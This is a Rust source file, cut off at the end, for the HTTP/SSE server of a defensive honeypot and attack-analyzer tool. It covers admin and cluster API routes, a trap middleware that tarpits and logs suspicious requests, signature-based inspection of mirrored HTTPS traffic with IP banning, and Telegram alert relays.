pub mod chart;
pub mod deploy;
pub mod fastnetmon;
pub mod telegram;

use axum::body::Body;
use axum::extract::{ConnectInfo, Path, Query, Request, State};
use axum::http::header::{AUTHORIZATION, CONTENT_TYPE, SERVER};
use axum::http::{HeaderMap, HeaderValue, StatusCode};
use axum::middleware::{self, Next};
use axum::response::sse::{Event as SseEvent, KeepAlive, Sse};
use axum::response::{Html, IntoResponse, Response};
use axum::routing::{delete, get, post, put};
use axum::{Json, Router};
use chrono::Utc;
use futures_core::Stream;
use serde::Deserialize;
use serde_json::{json, Value};
use std::collections::HashMap;
use std::convert::Infallible;
use std::net::{IpAddr, SocketAddr};
use std::sync::Arc;
use std::time::{Duration, Instant};
use subtle::ConstantTimeEq;
use tokio::sync::{broadcast, mpsc, Notify};

use crate::analyzer::{
    canonicalize_ip, is_intrinsic_safe_ip, normalize_block_duration_seconds, parse_target, Config,
    Engine, Event, TelegramNotifyPolicy,
};
use crate::cluster::{self, ClusterState, RunMode};
use crate::sigdb::{
    self, feed::LogFeedSummary, CompiledSignatureDb,
    NormalizeScratch, SignatureDbHandle, StackProfile,
};
use crate::store::StateStore;
use crate::traps;
use crate::VERSION;

const EMBEDDED_UI_HTML: &str = include_str!("../../web/index.html");

/// Options for constructing the Attack Analyzer HTTP/SSE server.
pub struct ServerOptions {
    pub engine: Arc<Engine>,
    pub store: Arc<StateStore>,
    pub admin_token: String,
    pub telegram_bot_token: String,
    pub telegram_chat_id: String,
    pub telegram_api_base: String,
    pub http_addr: String,
    pub udp_addr: String,
    pub firewall_enabled: bool,
    pub mode: RunMode,
    pub agent_token: String,
    pub data_dir: std::path::PathBuf,
    pub feeds_dir: std::path::PathBuf,
    pub bundle_sign_key: String,
    pub bundle_pubkey: String,
    pub canary_agents: Vec<String>,
}

pub struct AppState {
    pub engine: Arc<Engine>,
    pub store: Arc<StateStore>,
    pub cluster: Arc<ClusterState>,
    pub cluster_settings: std::sync::RwLock<deploy::ClusterSettings>,
    pub fastnetmon: fastnetmon::FastNetMonState,
    pub netflow: crate::analyzer::netflow::NetFlowHandle,
    pub decoys: std::sync::RwLock<crate::analyzer::decoy::DecoyHandle>,
    pub sniffer: std::sync::RwLock<Option<Arc<crate::analyzer::sniffer::SnifferHandle>>>,
    pub sigdb: SignatureDbHandle,
    pub allow_paths: sigdb::learning::AllowPathHandle,
    pub log_feed: Arc<std::sync::RwLock<LogFeedSummary>>,
    pub data_dir: std::path::PathBuf,
    pub feeds_dir: std::path::PathBuf,
    bundle_sign_key: String,
    bundle_pubkey: String,
    admin_token: String,
    default_tg_token: String,
    default_tg_chat_id: String,
    default_tg_api_base: String,
    tg_handle: Option<Arc<telegram::TelegramWorkerHandle>>,
    http_addr: String,
    udp_addr: String,
    firewall_enabled: bool,
    started_at: Instant,
    sse_tx: broadcast::Sender<Arc<String>>,
    sse_notify: Arc<Notify>,
}

impl AppState {
    pub fn is_admin_request(&self, headers: &HeaderMap) -> bool {
        self.is_valid_token(headers, None)
    }

    pub(crate) fn telegram_creds(&self) -> (String, String) {
        let (mut tok, mut chat) = self.store.telegram_settings();
        if tok.trim().is_empty() {
            tok = self.default_tg_token.clone();
        }
        if chat.trim().is_empty() {
            chat = self.default_tg_chat_id.clone();
        }
        (tok.trim().to_string(), chat.trim().to_string())
    }

    pub(crate) fn telegram_api_base(&self) -> String {
        let saved = self.store.telegram_api_base();
        if !saved.trim().is_empty() {
            telegram::normalize_telegram_api_base(&saved)
        } else {
            telegram::normalize_telegram_api_base(&self.default_tg_api_base)
        }
    }

    fn is_valid_token(&self, headers: &HeaderMap, query_token: Option<&str>) -> bool {
        if self.admin_token.is_empty() {
            return true;
        }
        let provided = headers
            .get(AUTHORIZATION)
            .and_then(|v| v.to_str().ok())
            .and_then(|s| s.strip_prefix("Bearer "))
            .map(str::trim)
            .or_else(|| query_token.map(str::trim))
            .unwrap_or("");
        if provided.is_empty() {
            return false;
        }
        provided
            .as_bytes()
            .ct_eq(self.admin_token.as_bytes())
            .into()
    }

    pub fn collect_honeypot(&self) -> Value {
        let snap = self.engine.snapshot();
        let mut val = serde_json::to_value(snap).unwrap_or_else(|_| json!({}));
        let (bot_tok, chat_id) = self.telegram_creds();
        let trusted_ips = self.store.snapshot().trusted_ips;
        if let Some(obj) = val.as_object_mut() {
            obj.insert(
                "web_traps".into(),
                serde_json::to_value(traps::list_summary()).unwrap_or(json!([])),
            );
            obj.insert("admin_chat_id".into(), json!(chat_id));
            obj.insert("telegram_api_base".into(), json!(self.telegram_api_base()));
            obj.insert("telegram_bot_configured".into(), json!(!bot_tok.is_empty()));
            obj.insert("telegram_policy".into(), json!(self.engine.telegram_policy()));
            let (dg_events, dg_buckets, dg_last_flush) = match &self.tg_handle {
                Some(h) => (
                    h.pending_events(),
                    h.pending_buckets(),
                    h.last_flush_at().map(|t| t.to_rfc3339()),
                ),
                None => (0, 0, None),
            };
            obj.insert("telegram_digest_pending".into(), json!(dg_events));
            obj.insert("telegram_digest_buckets".into(), json!(dg_buckets));
            obj.insert("telegram_digest_last_flush".into(), json!(dg_last_flush));
            let lm_until = self.engine.learning_mode_until();
            let lm_active = self.engine.is_learning_mode_active();
            let lm_rem_secs = lm_until
                .map(|t| (t - Utc::now()).num_seconds().max(0))
                .unwrap_or(0);
            obj.insert(
                "learning_mode".into(),
                json!({
                    "active": lm_active,
                    "until": lm_until.map(|t| t.to_rfc3339_opts(chrono::SecondsFormat::Millis, true)),
                    "remaining_seconds": lm_rem_secs,
                    "allow_paths_count": self.allow_paths.len(),
                    "stats": self.engine.learning_stats_snapshot(),
                }),
            );
            obj.insert("version".into(), json!(VERSION));
            obj.insert("firewall_enabled".into(), json!(self.firewall_enabled));
            obj.insert("http_addr".into(), json!(self.http_addr));
            obj.insert("udp_addr".into(), json!(self.udp_addr));
            obj.insert("trusted_ips".into(), json!(trusted_ips));
            let agents = self.cluster.list_agents();
            let online = agents.iter().filter(|a| a.status == "online").count();
            let cluster_nft_packets: u64 = agents
                .iter()
                .map(|a| a.nft_drop_packets)
                .fold(0u64, |acc, x| acc.saturating_add(x));
            let cluster_nft_bytes: u64 = agents
                .iter()
                .map(|a| a.nft_drop_bytes)
                .fold(0u64, |acc, x| acc.saturating_add(x));
            let (local_nft_pkts, local_nft_bytes) = self.engine.nft_drop_counters();
            let total_nft_packets = if agents.is_empty() {
                local_nft_pkts
            } else {
                cluster_nft_packets
            };
            let total_nft_bytes = if agents.is_empty() {
                local_nft_bytes
            } else {
                cluster_nft_bytes
            };
            if let Some(stats) = obj.get_mut("stats").and_then(|v| v.as_object_mut()) {
                let local_drops = stats
                    .get("blocked_drops")
                    .and_then(|v| v.as_u64())
                    .unwrap_or(0);
                stats.insert(
                    "blocked_drops".into(),
                    json!(local_drops.saturating_add(total_nft_packets)),
                );
                stats.insert("nft_drop_packets".into(), json!(total_nft_packets));
                stats.insert("nft_drop_bytes".into(), json!(total_nft_bytes));
            }
            let under_attack_nodes: Vec<String> = agents
                .iter()
                .filter(|a| a.under_attack)
                .map(|a| a.agent_id.clone())
                .collect();
            obj.insert(
                "cluster".into(),
                json!({
                    "mode": self.cluster.mode,
                    "bundle_version": self.cluster.bundle_version(),
                    "latest_ban_seq": self.cluster.latest_seq(),
                    "agents_total": agents.len(),
                    "agents_online": online,
                    "nft_drop_packets": total_nft_packets,
                    "nft_drop_bytes": total_nft_bytes,
                    "under_attack_nodes": under_attack_nodes,
                    "agents": agents,
                }),
            );
            obj.insert("fastnetmon".into(), self.fastnetmon.status_json());
            obj.insert(
                "sigdb_stats".into(),
                serde_json::to_value(&self.sigdb.load().stats).unwrap_or(json!({})),
            );
            let feed = self.log_feed.read().expect("log_feed").clone();
            obj.insert("log_feed".into(), serde_json::to_value(feed).unwrap_or(json!({})));
        }
        val
    }

    pub fn trigger_broadcast(&self) {
        self.sse_notify.notify_one();
    }
}

/// Builds the complete Axum router with trap middleware, REST API, SSE hub, and embedded Liquid Stealth UI.
pub fn build_router(opts: ServerOptions) -> (Router, Arc<AppState>) {
    let eng = opts.engine;
    let st = opts.store;

    // Restore persisted state into the engine
    let persisted = st.snapshot();
    if let Some(cfg) = persisted.config {
        eng.update_config(cfg);
    }
    if !persisted.trusted_ips.is_empty() {
        eng.set_trusted_ips(&persisted.trusted_ips);
    }
    if !persisted.blocked_ips.is_empty() {
        eng.restore_blocked(persisted.blocked_ips);
    }
    if let Some(policy) = persisted.telegram_policy {
        eng.set_telegram_policy(policy);
    }
    if persisted.learning_mode_until.is_some() {
        eng.set_learning_mode_until(persisted.learning_mode_until);
    }

    // Wire persistence hook
    let st_persist = Arc::clone(&st);
    eng.set_persist_hook(Arc::new(move |blocked| {
        let _ = st_persist.save_blocked(blocked);
    }));

    // Wire dual-lane Telegram alert worker (priority channel for critical exploits)
    let (crit_tx, crit_rx) = mpsc::channel(128);
    let (norm_tx, norm_rx) = mpsc::channel(512);
    eng.set_alert_channels(crit_tx, norm_tx);

    let (sse_tx, _) = broadcast::channel(32);
    let sse_notify = Arc::new(Notify::new());
    let data_dir = if opts.data_dir.as_os_str().is_empty() {
        sigdb::bundle::resolve_data_dir("")
    } else {
        opts.data_dir.clone()
    };
    let feeds_dir = if opts.feeds_dir.as_os_str().is_empty() {
        data_dir.join("feeds")
    } else {
        opts.feeds_dir.clone()
    };
    let (merged_defs, bundle_version) = sigdb::bundle::load_merged_from_dir(&data_dir);
    let sigdb = SignatureDbHandle::new(CompiledSignatureDb::compile(
        &merged_defs,
        StackProfile::Generic,
    ));
    let allow_paths = sigdb::learning::AllowPathHandle::new(sigdb::learning::load_allow_paths(&data_dir));
    if tokio::runtime::Handle::try_current().is_ok() {
        let watches = crate::analyzer::log_watch::load_log_watches(&data_dir);
        if !watches.is_empty() {
            crate::analyzer::log_watch::spawn_log_watchers(
                watches,
                Arc::clone(&eng),
                sigdb.clone(),
                allow_paths.clone(),
            );
        }
    }
    let log_feed_data = if opts.mode != RunMode::Agent {
        let candidates = [
            "/var/lib/attack-analyzer/bot-net.ipset.txt",
            "./data/bot-net.ipset.txt",
        ];
        candidates
            .iter()
            .find(|p| std::path::Path::new(p).exists())
            .map(|p| sigdb::feed::load_log_feed(p, &eng))
            .unwrap_or_default()
    } else {
        LogFeedSummary::default()
    };
    let log_feed = Arc::new(std::sync::RwLock::new(log_feed_data));
    let loaded_cluster_settings = deploy::load_cluster_settings(&data_dir);
    let cluster_token = if !loaded_cluster_settings.agent_token_override.is_empty() {
        loaded_cluster_settings.agent_token_override.clone()
    } else if opts.agent_token.trim().is_empty() {
        opts.admin_token.trim().to_string()
    } else {
        opts.agent_token.trim().to_string()
    };
    let cluster = Arc::new(ClusterState::new(
        opts.mode,
        cluster_token,
        bundle_version,
    ));
    cluster.set_online_ttl_secs(loaded_cluster_settings.heartbeat_timeout_secs);
    if !opts.canary_agents.is_empty() {
        cluster.set_canary_agents(opts.canary_agents.clone());
    }
    let tg_handle = if tokio::runtime::Handle::try_current().is_ok() {
        Some(telegram::spawn_telegram_worker(
            Arc::clone(&eng),
            Arc::clone(&st),
            Arc::clone(&cluster),
            opts.telegram_bot_token.clone(),
            opts.telegram_chat_id.clone(),
            opts.telegram_api_base.clone(),
            crit_rx,
            norm_rx,
        ))
    } else {
        None
    };

    let fnm_settings = fastnetmon::load_settings(&data_dir);
    let fnm_env_tok = std::env::var("ATTACK_ANALYZER_FNM_WEBHOOK_TOKEN").unwrap_or_default();
    let fnm_env_pass = std::env::var("ATTACK_ANALYZER_FNM_API_PASS").unwrap_or_default();
    let fastnetmon_state = fastnetmon::FastNetMonState::new(fnm_settings, fnm_env_tok, fnm_env_pass);
    let state = Arc::new(AppState {
        engine: Arc::clone(&eng),
        store: Arc::clone(&st),
        cluster,
        cluster_settings: std::sync::RwLock::new(loaded_cluster_settings),
        fastnetmon: fastnetmon_state,
        netflow: crate::analyzer::netflow::NetFlowHandle::inactive(),
        decoys: std::sync::RwLock::new(crate::analyzer::decoy::DecoyHandle::inactive()),
        sniffer: std::sync::RwLock::new(None),
        sigdb,
        allow_paths,
        log_feed,
        data_dir,
        feeds_dir,
        bundle_sign_key: opts.bundle_sign_key.trim().to_string(),
        bundle_pubkey: opts.bundle_pubkey.trim().to_string(),
        admin_token: opts.admin_token.trim().to_string(),
        default_tg_token: opts.telegram_bot_token.trim().to_string(),
        default_tg_chat_id: opts.telegram_chat_id.trim().to_string(),
        default_tg_api_base: opts.telegram_api_base.trim().to_string(),
        tg_handle,
        http_addr: opts.http_addr,
        udp_addr: opts.udp_addr,
        firewall_enabled: opts.firewall_enabled,
        started_at: Instant::now(),
        sse_tx,
        sse_notify: Arc::clone(&sse_notify),
    });

    // Wire engine events -> SSE broadcast
    let notify_hook = Arc::clone(&sse_notify);
    eng.set_event_hook(Arc::new(move |_| {
        notify_hook.notify_one();
    }));

    // Spawn coalescing SSE broadcaster task
    if tokio::runtime::Handle::try_current().is_ok() {
        let st_weak = Arc::downgrade(&state);
        tokio::spawn(async move {
            loop {
                sse_notify.notified().await;
                let Some(st_ref) = st_weak.upgrade() else {
                    break;
                };
                if st_ref.sse_tx.receiver_count() == 0 {
                    continue;
                }
                if let Ok(payload) = serde_json::to_string(&st_ref.collect_honeypot()) {
                    let _ = st_ref.sse_tx.send(Arc::new(payload));
                }
            }
        });
    }

    let router = Router::new()
        .route("/", get(handle_ui))
        .route("/index.html", get(handle_ui))
        .route("/api/v1/health", get(handle_health))
        .route("/api/v1/status", get(handle_status))
        .route("/api/v1/honeypot", get(handle_get_honeypot))
        .route("/api/v1/honeypot/config", put(handle_update_config))
        .route("/api/v1/honeypot/block", post(handle_block_ip))
        .route("/api/v1/honeypot/block-batch", post(handle_block_batch))
        .route("/api/v1/honeypot/unblock/{ip}", delete(handle_unblock_ip))
        .route("/api/v1/honeypot/clear", post(handle_clear_events))
        .route("/api/v1/honeypot/simulate", post(handle_simulate))
        .route("/api/v1/ingest/event", post(handle_ingest_event))
        .route("/api/v1/auth/check", post(handle_auth_check))
        .route("/api/v1/telegram/test", post(handle_telegram_test))
        .route("/api/v1/telegram/digest/flush", post(handle_telegram_digest_flush))
        .route("/api/v1/stream", get(handle_stream))
        .route("/api/v1/sigdb/stats", get(handle_sigdb_stats))
        .route("/api/v1/sigdb/rules", get(handle_sigdb_rules))
        .route("/api/v1/sigdb/test", post(handle_sigdb_test))
        .route("/api/v1/sigdb/bundle", get(handle_sigdb_bundle))
        .route("/api/v1/sigdb/feeds", get(handle_get_feeds).put(handle_put_feeds))
        .route("/api/v1/sigdb/overrides", get(handle_get_overrides).put(handle_put_overrides))
        .route("/api/v1/sigdb/reload", post(handle_sigdb_reload))
        .route("/api/v1/sigdb/rollback", post(handle_sigdb_rollback))
        .route("/api/v1/sigdb/promote", post(handle_sigdb_promote))
        .route("/api/v1/sigdb/update", post(handle_sigdb_update))
        .route("/api/v1/learning/status", get(handle_learning_status))
        .route("/api/v1/learning/mode", post(handle_learning_mode))
        .route(
            "/api/v1/learning/allow-paths",
            get(handle_get_allow_paths).put(handle_put_allow_paths),
        )
        .route("/api/v1/learning/clean-corpus", get(handle_get_clean_corpus))
        .route("/api/v1/learning/not-an-attack", post(handle_not_an_attack))
        .route("/api/v1/learning/confirm-attack", post(handle_confirm_attack))
        .route(
            "/api/v1/learning/bruteforce-candidates",
            get(handle_bruteforce_candidates),
        )
        .route("/api/v1/learning/calibrate", post(handle_learning_calibrate))
        .route("/api/v1/learning/discover-logs", post(handle_learning_discover_logs))
        .route(
            "/api/v1/learning/log-watches",
            get(handle_get_log_watches).put(handle_put_log_watches),
        )
        .route("/api/v1/inspect", axum::routing::any(handle_inspect_mirror))
        .route("/api/v1/feeds/log-summary", get(handle_log_feed_summary))
        .route("/api/v1/feeds/import-top", post(handle_import_log_feed_top))
        .route("/api/v1/feeds/apply-threat-intel", post(handle_apply_threat_intel))
        .route("/api/v1/cluster/heartbeat", post(cluster::handle_heartbeat))
        .route("/api/v1/cluster/reports", post(cluster::handle_reports))
        .route("/api/v1/cluster/bans/delta", get(cluster::handle_bans_delta))
        .route("/api/v1/cluster/bundle/manifest", get(cluster::handle_bundle_manifest))
        .route("/api/v1/cluster/bundle/download", get(cluster::handle_bundle_download))
        .route("/api/v1/cluster/allow-paths", get(cluster::handle_cluster_allow_paths))
        .route("/api/v1/cluster/learning/calibrate", post(handle_cluster_learning_calibrate))
        .route("/api/v1/cluster/learning/discover-logs", post(handle_cluster_learning_discover_logs))
        .route(
            "/api/v1/cluster/learning/log-watches",
            get(handle_cluster_get_log_watches).put(handle_cluster_put_log_watches),
        )
        .route("/api/v1/cluster/telegram/relay", post(handle_cluster_telegram_relay))
        .route(
            "/api/v1/cluster/fastnetmon/relay",
            post(handle_cluster_fnm_relay),
        )
        .route("/api/v1/cluster/agents", get(cluster::handle_list_agents))
        .route(
            "/api/v1/cluster/agents/{id}/send-chart",
            post(handle_send_agent_chart),
        )
        .route(
            "/api/v1/cluster/settings",
            get(handle_get_cluster_settings).put(handle_put_cluster_settings),
        )
        .route(
            "/api/v1/cluster/settings/generate-token",
            post(handle_generate_cluster_token),
        )
        .route("/api/v1/cluster/deploy-ssh", post(handle_cluster_deploy_ssh))
        .route("/api/v1/sensor/status", get(handle_sensor_status))
        .route(
            "/api/v1/integrations/fastnetmon/webhook",
            post(handle_fnm_webhook),
        )
        .route(
            "/api/v1/integrations/fastnetmon/settings",
            get(handle_get_fnm_settings).put(handle_put_fnm_settings),
        )
        .route(
            "/api/v1/integrations/fastnetmon/status",
            get(handle_get_fnm_status),
        )
        .route(
            "/api/v1/integrations/fastnetmon/blackhole",
            post(handle_fnm_blackhole),
        )
        .route(
            "/api/v1/integrations/fastnetmon/blackhole/{ip}",
            delete(handle_fnm_unblackhole),
        )
        .route(
            "/api/v1/cluster/agents/{id}",
            delete(cluster::handle_revoke_agent),
        )
        .layer(middleware::from_fn_with_state(
            Arc::clone(&state),
            trap_middleware,
        ))
        .with_state(Arc::clone(&state));

    (router, state)
}

fn extract_client_ip(headers: &HeaderMap, peer: Option<SocketAddr>) -> String {
    let remote_ip = peer.map(|s| canonicalize_ip(s.ip()));
    let trust_proxy = remote_ip.map(is_intrinsic_safe_ip).unwrap_or(true);

    if trust_proxy {
        if let Some(real) = headers.get("x-real-ip").and_then(|v| v.to_str().ok()) {
            if let Ok(ip) = real.trim().parse::<IpAddr>() {
                return canonicalize_ip(ip).to_string();
            }
        }
        if let Some(xff) = headers.get("x-forwarded-for").and_then(|v| v.to_str().ok()) {
            if let Some(first) = xff.split(',').next() {
                if let Ok(ip) = first.trim().parse::<IpAddr>() {
                    return canonicalize_ip(ip).to_string();
                }
            }
        }
    }
    remote_ip.map(|ip| ip.to_string()).unwrap_or_default()
}

fn query_token_from_uri(uri: &axum::http::Uri) -> Option<String> {
    let q = uri.query()?;
    for pair in q.split('&') {
        if let Some(v) = pair.strip_prefix("token=") {
            return Some(percent_decode_simple(v));
        }
    }
    None
}

fn percent_decode_simple(s: &str) -> String {
    let bytes = s.as_bytes();
    let mut out = Vec::with_capacity(bytes.len());
    let mut i = 0;
    while i < bytes.len() {
        if bytes[i] == b'%' && i + 2 < bytes.len() {
            if let Ok(hex_str) = std::str::from_utf8(&bytes[i + 1..i + 3]) {
                if let Ok(b) = u8::from_str_radix(hex_str, 16) {
                    out.push(b);
                    i += 3;
                    continue;
                }
            }
        } else if bytes[i] == b'+' {
            out.push(b' ');
            i += 1;
            continue;
        }
        out.push(bytes[i]);
        i += 1;
    }
    String::from_utf8_lossy(&out).into_owned()
}

async fn trap_middleware(
    State(state): State<Arc<AppState>>,
    req: Request<Body>,
    next: Next,
) -> Response {
    let cfg = state.engine.config();
    let peer = req.extensions().get::<ConnectInfo<SocketAddr>>().map(|c| c.0);
    let ip = extract_client_ip(req.headers(), peer);
    let path = req.uri().path().to_string();
    if path == "/api/v1/inspect" {
        return next.run(req).await;
    }
    let qtok = query_token_from_uri(req.uri());

    let is_cluster_api = path.starts_with("/api/v1/cluster/")
        && state.cluster.verify_agent_token(req.headers());
    let is_admin_api = is_cluster_api
        || (path.starts_with("/api/v1/") && state.is_valid_token(req.headers(), qtok.as_deref()));

    if cfg.enabled && !is_admin_api && !ip.is_empty() && state.engine.is_blocked_str(&ip) {
        if path.starts_with("/api/v1/auth") {
            let mut resp = (
                StatusCode::TOO_MANY_REQUESTS,
                Json(json!({"error": "Слишком много попыток входа, попробуйте позже"})),
            )
                .into_response();
            resp.headers_mut()
                .insert(SERVER, HeaderValue::from_static("nginx/1.24.0"));
            return resp;
        }
        let mut resp = (
            StatusCode::FORBIDDEN,
            [(CONTENT_TYPE, "text/html; charset=utf-8")],
            "<html><head><title>403 Forbidden</title></head><body><center><h1>403 Forbidden</h1></center><hr><center>nginx/1.24.0</center></body></html>",
        )
            .into_response();
        resp.headers_mut()
            .insert(SERVER, HeaderValue::from_static("nginx/1.24.0"));
        return resp;
    }

    if cfg.enabled
        && cfg.web_traps_enabled
        && !is_admin_api
        && !state.engine.is_whitelisted_str(&ip)
    {
        if let Some(rule) = traps::match_request(req.method(), req.uri(), req.headers()) {
            if cfg.tarpit_delay_ms > 0 {
                let delay = Duration::from_millis(cfg.tarpit_delay_ms.min(2000));
                tokio::time::sleep(delay).await;
            }

            let ua = req
                .headers()
                .get("user-agent")
                .and_then(|v| v.to_str().ok())
                .unwrap_or("")
                .to_string();
            let raw_req = format!(
                "{} {}",
                req.method(),
                req.uri()
                    .path_and_query()
                    .map(|pq| pq.as_str())
                    .unwrap_or(req.uri().path())
            );

            state.engine.record_event(
                Event {
                    id: String::new(),
                    timestamp: Utc::now(),
                    layer: "http".into(),
                    category: rule.category.into(),
                    severity: rule.severity.into(),
                    source_ip: ip,
                    source_port: 0,
                    target: path,
                    action: "deceptive_decoy_tarpit".into(),
                    details: rule.description.into(),
                    payload_hex: hex::encode(raw_req.as_bytes()),
                    user_agent: ua,
                },
                true,
            );

            let status =
                StatusCode::from_u16(rule.status_code).unwrap_or(StatusCode::OK);
            let mut resp = (status, rule.decoy_body).into_response();
            resp.headers_mut()
                .insert(SERVER, HeaderValue::from_static("nginx/1.24.0"));
            if let Ok(ct) = HeaderValue::from_str(rule.content_type) {
                resp.headers_mut().insert(CONTENT_TYPE, ct);
            }
            return resp;
        }
    }

    next.run(req).await
}

fn require_auth(
    state: &AppState,
    headers: &HeaderMap,
    query_token: Option<&str>,
) -> Result<(), (StatusCode, Json<Value>)> {
    if state.is_valid_token(headers, query_token) {
        Ok(())
    } else {
        Err((
            StatusCode::UNAUTHORIZED,
            Json(json!({"error": "unauthorized: valid Bearer token required"})),
        ))
    }
}

async fn handle_ui() -> impl IntoResponse {
    (
        [(axum::http::header::CACHE_CONTROL, "no-store")],
        Html(EMBEDDED_UI_HTML),
    )
}

async fn handle_health(State(state): State<Arc<AppState>>) -> Json<Value> {
    Json(json!({
        "status": "ok",
        "service": "obwg-attack-analyzer",
        "version": VERSION,
        "uptime_seconds": state.started_at.elapsed().as_secs(),
    }))
}

/// Backwards-compatible wrapper using `default_allow_paths()` (always rejects traversal/injection chars).
pub fn is_benign_client_endpoint(method: &axum::http::Method, path: &[u8], query: &[u8]) -> bool {
    sigdb::learning::default_allow_paths()
        .iter()
        .any(|r| r.matches(method, path, query, "", ""))
}

async fn handle_inspect_mirror(
    State(state): State<Arc<AppState>>,
    peer: Option<axum::extract::Extension<ConnectInfo<SocketAddr>>>,
    headers: HeaderMap,
    body: axum::body::Bytes,
) -> StatusCode {
    // Only trust mirrored headers from loopback/LAN reverse-proxy (Nginx/Angie/Apache) or valid token
    let remote_ip = peer.map(|p| canonicalize_ip(p.0 .0.ip()));
    let trusted_proxy = remote_ip.map(is_intrinsic_safe_ip).unwrap_or(false)
        || state.is_valid_token(&headers, None);
    if !trusted_proxy {
        return StatusCode::FORBIDDEN;
    }

    let client_ip = headers
        .get("x-real-ip")
        .and_then(|v| v.to_str().ok())
        .map(str::trim)
        .filter(|s| !s.is_empty())
        .and_then(|s| s.parse::<IpAddr>().ok())
        .map(|ip| canonicalize_ip(ip).to_string())
        .unwrap_or_default();

    if client_ip.is_empty() || state.engine.is_whitelisted_str(&client_ip) {
        return StatusCode::NO_CONTENT;
    }

    let orig_uri = headers
        .get("x-original-uri")
        .and_then(|v| v.to_str().ok())
        .unwrap_or("/");
    let orig_method = headers
        .get("x-original-method")
        .and_then(|v| v.to_str().ok())
        .unwrap_or("GET")
        .parse::<axum::http::Method>()
        .unwrap_or(axum::http::Method::GET);

    let (path, query) = match orig_uri.split_once('?') {
        Some((p, q)) => (p.as_bytes(), q.as_bytes()),
        None => (orig_uri.as_bytes(), &[][..]),
    };

    if state.allow_paths.is_allowed(&orig_method, path, query, &headers) {
        return StatusCode::NO_CONTENT;
    }

    let db = state.sigdb.load();
    let max_body = body.len().min(64 * 1024);
    let mut scratch = NormalizeScratch::with_capacity(256, 256);
    if let Some(hit) = db.inspect_raw(&orig_method, path, query, &headers, &body[..max_body], &mut scratch) {
        let ua = headers
            .get("user-agent")
            .and_then(|v| v.to_str().ok())
            .unwrap_or("")
            .to_string();
        let is_learning = state.engine.is_learning_mode_active();
        let is_audit = hit.mode == crate::sigdb::SigMode::Audit
            && !crate::analyzer::sniffer::is_high_confidence_audit_exploit(&hit.meta.id);
        let sev = format!("{:?}", hit.meta.severity).to_ascii_lowercase();
        let ev = Event {
            id: String::new(),
            timestamp: Utc::now(),
            layer: "https_mirror".into(),
            category: hit.meta.category.clone(),
            severity: sev,
            source_ip: client_ip.clone(),
            source_port: 443,
            target: format!("{orig_method} {orig_uri}"),
            action: if is_learning {
                "learning_audit".into()
            } else if is_audit {
                "audit_only".into()
            } else {
                "https_443_ban".into()
            },
            details: format!(
                "{} ({:?}, cve={}) via Nginx 443 mirror",
                hit.meta.id,
                hit.stage,
                hit.meta.cve_ids.join(",")
            ),
            payload_hex: String::new(),
            user_agent: ua,
        };
        if is_audit || is_learning {
            state.engine.record_passive_event(ev);
        } else {
            let reason = format!("{} (HTTPS:443)", hit.meta.id);
            let dur = state.engine.config().block_duration_seconds;
            state
                .engine
                .block_target_with_duration(&client_ip, &reason, 1, dur);
            state
                .cluster
                .record_ban_delta("add", &client_ip, &reason, dur, "server");
            state.engine.record_passive_event(ev);
            state.trigger_broadcast();
        }
    }

    StatusCode::NO_CONTENT
}

#[derive(Deserialize, Default)]
struct TelegramTestReq {
    #[serde(default)]
    api_base: String,
    #[serde(default)]
    bot_token: String,
    #[serde(default)]
    chat_id: String,
}

#[derive(Deserialize)]
struct TelegramRelayReq {
    #[serde(default)]
    api_base: String,
    bot_token: String,
    chat_id: String,
    #[serde(default)]
    text: String,
    #[serde(default)]
    caption: String,
    #[serde(default)]
    photo_b64: String,
}

async fn handle_cluster_telegram_relay(
    State(state): State<Arc<AppState>>,
    headers: HeaderMap,
    Json(req): Json<TelegramRelayReq>,
) -> Result<Json<Value>, (StatusCode, Json<Value>)> {
    if !state.cluster.verify_agent_token(&headers) {
        return Err((
            StatusCode::UNAUTHORIZED,
            Json(json!({"error": "invalid agent token"})),
        ));
    }
    let client = reqwest::Client::builder()
        .timeout(Duration::from_secs(12))
        .build()
        .unwrap_or_else(|_| reqwest::Client::new());
    if !req.photo_b64.trim().is_empty() {
        let png = telegram::base64_decode(&req.photo_b64).map_err(|e| {
            (
                StatusCode::BAD_REQUEST,
                Json(json!({"error": format!("invalid photo_b64: {e}")})),
            )
        })?;
        let cap = if !req.caption.trim().is_empty() {
            &req.caption
        } else {
            &req.text
        };
        telegram::send_telegram_photo(
            &client,
            &req.api_base,
            &req.bot_token,
            &req.chat_id,
            &png,
            cap,
        )
        .await
        .map_err(|e| (StatusCode::BAD_GATEWAY, Json(json!({"error": e}))))?;
    } else {
        telegram::send_telegram_message(&client, &req.api_base, &req.bot_token, &req.chat_id, &req.text)
            .await
            .map_err(|e| (StatusCode::BAD_GATEWAY, Json(json!({"error": e}))))?;
    }
    Ok(Json(json!({ "ok": true, "relayed": true })))
}

async fn handle_send_agent_chart(
    State(state): State<Arc<AppState>>,
    headers: HeaderMap,
    Path(id): Path<String>,
) -> Result<Json<Value>, (StatusCode, Json<Value>)> {
    require_auth(&state, &headers, None)?;
    let rec = state
        .cluster
        .list_agents()
        .into_iter()
        .find(|a| a.agent_id == id)
        .ok_or_else(|| {
            (
                StatusCode::NOT_FOUND,
                Json(json!({"error": format!("agent '{id}' not found")})),
            )
        })?;
    let (tok, chat) = state.telegram_creds();
    if tok.is_empty() || chat.is_empty() {
        return Err((
            StatusCode::BAD_REQUEST,
            Json(json!({"error": "Telegram Bot Token или Chat ID не заданы"})),
        ));
    }
    let base = state.telegram_api_base();
    let png = chart::render_pps_chart_png(
        &rec.agent_id,
        &rec.region,
        rec.current_pps,
        rec.peak_pps,
        rec.under_attack,
        &rec.pps_history,
    );
    let caption = telegram::format_ddos_chart_caption(&rec);
    let client = reqwest::Client::builder()
        .timeout(Duration::from_secs(12))
        .build()
        .unwrap_or_else(|_| reqwest::Client::new());
    let via = telegram::send_telegram_photo_with_relay(
        &client,
        &state.cluster,
        &base,
        &tok,
        &chat,
        &png,
        &caption,
    )
    .await
    .map_err(|e| (StatusCode::BAD_GATEWAY, Json(json!({"error": e}))))?;
    Ok(Json(json!({
        "ok": true,
        "agent_id": rec.agent_id,
        "via": via,
        "bytes": png.len(),
    })))
}

async fn handle_telegram_digest_flush(
    State(state): State<Arc<AppState>>,
    headers: HeaderMap,
) -> Result<Json<Value>, (StatusCode, Json<Value>)> {
    require_auth(&state, &headers, None)?;
    let Some(handle) = &state.tg_handle else {
        return Err((
            StatusCode::SERVICE_UNAVAILABLE,
            Json(json!({ "error": "Telegram worker не запущен" })),
        ));
    };
    let res = handle.flush_now().await;
    state.trigger_broadcast();
    Ok(Json(json!({
